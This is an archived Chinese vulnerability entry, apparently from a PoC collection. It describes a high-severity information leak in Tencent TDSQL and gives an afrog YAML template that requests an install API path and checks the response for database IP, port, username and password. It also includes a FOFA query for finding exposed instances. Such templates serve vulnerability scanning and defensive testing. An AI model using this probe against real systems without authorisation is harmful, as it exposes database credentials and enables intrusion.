---
title: 'tencent-tdsql-leak: 腾讯 TDSQL 数据库信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 腾讯
product: 腾讯TDSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tencent-tdsql-leak.yaml
biupoc_url: https://poc.biu.life/ti/TxwklWLgGQEqY5BehgaKOPhTKpE-4XXu3nDVSfn-4Awoe89bwTruHwOiuXkHljIkF-QCZi4YQTxFH8mWJjkwjAZ0s0_aQdMF60m44B_UG7M3
references:
- https://github.com/ranhn/TDSQL
- https://blog.51cto.com/u_16289972/7741085
---

# tencent-tdsql-leak: 腾讯 TDSQL 数据库信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TxwklWLgGQEqY5BehgaKOPhTKpE-4XXu3nDVSfn-4Awoe89bwTruHwOiuXkHljIkF-QCZi4YQTxFH8mWJjkwjAZ0s0_aQdMF60m44B_UG7M3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：腾讯TDSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="TDSQL"

## PoC

```yaml
id: tencent-tdsql-leak

info:
  name: 腾讯 TDSQL 数据库信息泄露
  author: zan8in
  severity: high
  verified: false
  description: |-
    fofa: app="TDSQL"
  tags: tencent,tdsql,leak,disclosure
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /tdsqlpcloud/index.php/api/install/get_db_info
    expression: |-
      response.status == 200 &&
      response.body.bcontains(b'"ip":"') &&
      response.body.bcontains(b'"port":"') &&
      response.body.bcontains(b'"user":"') &&
      response.body.bcontains(b'"pwd":"')
expression: r0()
```

独立文件：[`pocs/2025/2025_tencent-tdsql-leak-腾讯-tdsql-数据库信息泄露.yaml`](../../pocs/2025/2025_tencent-tdsql-leak-腾讯-tdsql-数据库信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tencent-tdsql-leak.yaml
- https://github.com/ranhn/TDSQL
- https://blog.51cto.com/u_16289972/7741085
